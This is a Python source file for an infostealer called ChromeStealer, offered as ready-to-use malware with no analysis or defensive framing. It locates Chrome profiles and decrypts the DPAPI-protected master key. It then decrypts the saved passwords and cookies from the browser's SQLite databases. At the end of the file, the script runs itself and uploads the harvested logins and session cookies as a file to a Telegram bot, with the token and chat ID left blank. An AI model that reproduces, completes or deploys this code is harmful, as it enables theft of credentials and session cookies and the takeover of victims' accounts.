import os
import json
import requests
import base64
import sqlite3
import win32crypt
import urllib.request
import uuid
from Crypto.Cipher import AES
import re
from shutil import copy2
import hashlib

class ChromeStealer:
    def __init__(self):
        # Initialize pre-built paths with "{CHROME_VERSION}" to replace later
        self.CHROME_PATH = os.path.normpath(f"{os.environ['USERPROFILE']}\\AppData\\Local\\Google" + "\\{CHROME_VERSION}\\User Data")
        self.CHROME_PATH_LOCAL_STATE = os.path.normpath(f"{os.environ['USERPROFILE']}\\AppData\\Local\\Google" + "\\{CHROME_VERSION}\\User Data\\Local State")

        self.log = []
        self.hashes = []

    def getSecretKey(self, chromeVersion):
        try:
            # Replace {CHROME_VERSION} for with parameter to get secret key for the requested chromeVersion (param)
            localStatePath = self.CHROME_PATH_LOCAL_STATE.format(CHROME_VERSION="".join(chromeVersion))

            # Open the Local State file and parse content as json
            with open(localStatePath, "r", encoding='utf-8') as f:
                local_state = f.read()
                local_state = json.loads(local_state)

            # Read the secretKey from json and decrypt it using win32crypt API
            secretKey = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
            secretKey = secretKey[5:]   # remove DPAPI prefix (DPAPI)
            secretKey = win32crypt.CryptUnprotectData(secretKey, None, None, None, 0)[1]
            return secretKey

        except Exception as e:
            print(f"[ERR] Chrome secretkey cannot be found for {chromeVersion}: {str(e)}")
            return None

    def decryptPassword(self, ciphertext, secretKey):  
        try:
            if not ciphertext or len(ciphertext) < 3:
                return None
            # V10, V11, V20, etc.
            if ciphertext[:3] == b'v10' or ciphertext[:3] == b'v11' or ciphertext[:3] == b'v20':
                initVector = ciphertext[3:15]
                encryptedPassword = ciphertext[15:-16]  # 192bit (12 byte IV + 16 byte tag)
                cipher = AES.new(secretKey, AES.MODE_GCM, initVector)
                decryptedPassword = cipher.decrypt(encryptedPassword).decode('utf-8')
                return decryptedPassword
            elif ciphertext[:3] == b'v80':
                # AES-256-GCM with 16-byte IV and 16-byte tag
                initVector = ciphertext[3:19]
                encryptedPassword = ciphertext[19:-16]
                cipher = AES.new(secretKey, AES.MODE_GCM, initVector)
                decryptedPassword = cipher.decrypt(encryptedPassword).decode('utf-8')
                return decryptedPassword
            else:
                # Fallback for older versions or unknown prefix
                return ciphertext.decode('utf-8', errors='ignore')
        except Exception as e:
            print(f"[ERR] Unable to decrypt password: {str(e)}")
            return None

    def getLogins(self, chromePath, secretKey):
        # Detect profiles
        try:
            profiles = [element for element in os.listdir(chromePath) if re.search("^Profile*|^Default$", element) is not None]
        except FileNotFoundError:
            print(f"[ERR] Chrome path not found: {chromePath}")
            return {"logins": [], "cookies": []}

        profilesData = {"logins": [], "cookies": []}

        for profile in profiles:
            # ------------------------------------------------------------------------------
            # Get path of the Login Data SQLite file
            dbPath = os.path.normpath(f"{chromePath}\\{profile}\\Login Data")
            if not os.path.exists(dbPath):
                continue

            # Create temporary copy to prevent errors if chrome is currently in use
            tmpDb = "tmpX0000_login.db"
            try:
                copy2(dbPath, tmpDb)
                conn = sqlite3.connect(tmpDb)
                cur = conn.cursor()
                # Select data using SQL SELECT statement
                cur.execute("SELECT action_url, username_value, password_value FROM logins")
                rows = cur.fetchall()
                for res in rows:
                    url = res[0]
                    user = res[1]
                    password = res[2]
                    if user and password:
                        password = self.decryptPassword(password, secretKey)
                        loginJson = {"url": url, "user": user, "password": password}

                        loginHash = hashlib.md5(json.dumps(loginJson).encode()).hexdigest()
                        if loginHash not in self.hashes:
                            self.hashes.append(loginHash)
                            profilesData["logins"].append(loginJson)
                cur.close()
                conn.close()
            except Exception as e:
                print(f"[ERR] Error processing logins for profile {profile}: {str(e)}")
            finally:
                if os.path.exists(tmpDb):
                    os.remove(tmpDb)

            # ------------------------------------------------------------------------------
            # Cookies: Check both Network/Cookies and root Cookies
            cookiePaths = [
                os.path.normpath(f"{chromePath}\\{profile}\\Network\\Cookies"),
                os.path.normpath(f"{chromePath}\\{profile}\\Cookies")
            ]
            
            for cookieDbPath in cookiePaths:
                if not os.path.exists(cookieDbPath):
                    continue
                
                tmpDb = "tmpX0000_cookie.db"
                try:
                    copy2(cookieDbPath, tmpDb)
                    conn = sqlite3.connect(tmpDb)
                    cur = conn.cursor()
                    # Newer Chrome has 'samesite' column, older might not. We'll handle both.
                    try:
                        cur.execute("SELECT name, value, encrypted_value, host_key, path, expires_utc, is_secure, is_httponly, samesite FROM cookies")
                    except sqlite3.OperationalError:
                        # Fallback for older schema
                        cur.execute("SELECT name, value, encrypted_value, host_key, path, expires_utc, is_secure, is_httponly FROM cookies")
                        rows = cur.fetchall()
                        # Process without samesite
                        for res in rows:
                            name, value, encryptedValue, domain, path, expiresUtc, isSecure, isHttpOnly = res
                            sameSite = None
                            if encryptedValue:
                                cookieValue = self.decryptPassword(encryptedValue, secretKey)
                            elif value:
                                cookieValue = value
                            else:
                                continue
                            cookieJson = {
                                "name": name, "value": cookieValue, "domain": domain, "path": path,
                                "expiresUtc": expiresUtc, "httpOnly": isHttpOnly, "secure": isSecure, "sameSite": sameSite
                            }
                            cookieHash = hashlib.md5(json.dumps(cookieJson).encode()).hexdigest()
                            if cookieHash not in self.hashes:
                                self.hashes.append(cookieHash)
                                profilesData["cookies"].append(cookieJson)
                    else:
                        rows = cur.fetchall()
                        for res in rows:
                            name, value, encryptedValue, domain, path, expiresUtc, isSecure, isHttpOnly, sameSite = res
                            if encryptedValue:
                                cookieValue = self.decryptPassword(encryptedValue, secretKey)
                            elif value:
                                cookieValue = value
                            else:
                                continue
                            cookieJson = {
                                "name": name, "value": cookieValue, "domain": domain, "path": path,
                                "expiresUtc": expiresUtc, "httpOnly": isHttpOnly, "secure": isSecure, "sameSite": sameSite
                            }
                            cookieHash = hashlib.md5(json.dumps(cookieJson).encode()).hexdigest()
                            if cookieHash not in self.hashes:
                                self.hashes.append(cookieHash)
                                profilesData["cookies"].append(cookieJson)
                    cur.close()
                    conn.close()
                except Exception as e:
                    print(f"[ERR] Error processing cookies for profile {profile}: {str(e)}")
                finally:
                    if os.path.exists(tmpDb):
                        os.remove(tmpDb)
                break  # Only process one cookie DB per profile

        return profilesData

    def steal(self):
        # Entrypoint of ChromeStealer
        for chromeVersion in ['chrome', 'chrome dev', 'chrome beta', 'chrome canary']:
            chromePath = self.CHROME_PATH.format(CHROME_VERSION="".join(chromeVersion))
            if os.path.exists(chromePath):
                secretKey = self.getSecretKey(chromeVersion)
                if secretKey:
                    chromeVersionDataDump = self.getLogins(chromePath, secretKey)
                    self.log.append({"chromeVersion": chromeVersion, "data": chromeVersionDataDump })
                else:
                    print(f"[WARN] No secret key found for {chromeVersion}, skipping.")

    def getLogs(self):
        data = self.log
        self.log = []
        return data

TOKEN = ""
CHAT_ID = ""
stealer = ChromeStealer()
stealer.steal()
content = str(stealer.getLogs()).encode("utf-8")
boundary = uuid.uuid4().hex
body = (
    f"--{boundary}\r\n"
    'Content-Disposition: form-data; name="chat_id"\r\n\r\n'
    f"{CHAT_ID}\r\n"
    f"--{boundary}\r\n"
    'Content-Disposition: form-data; name="document"; filename="log.txt"\r\n'
    "Content-Type: text/plain; charset=utf-8\r\n\r\n"
).encode("utf-8") + content + f"\r\n--{boundary}--\r\n".encode("utf-8")

req = urllib.request.Request(
    f"https://api.telegram.org/bot{TOKEN}/sendDocument",
    data=body,
    headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
    method="POST"
)

try:
    with urllib.request.urlopen(req, timeout=30) as response:
        response.read()
    print("[OK] Logs sent to Telegram.")
except Exception as e:
    print(f"[ERR] Failed to send to Telegram: {str(e)}")
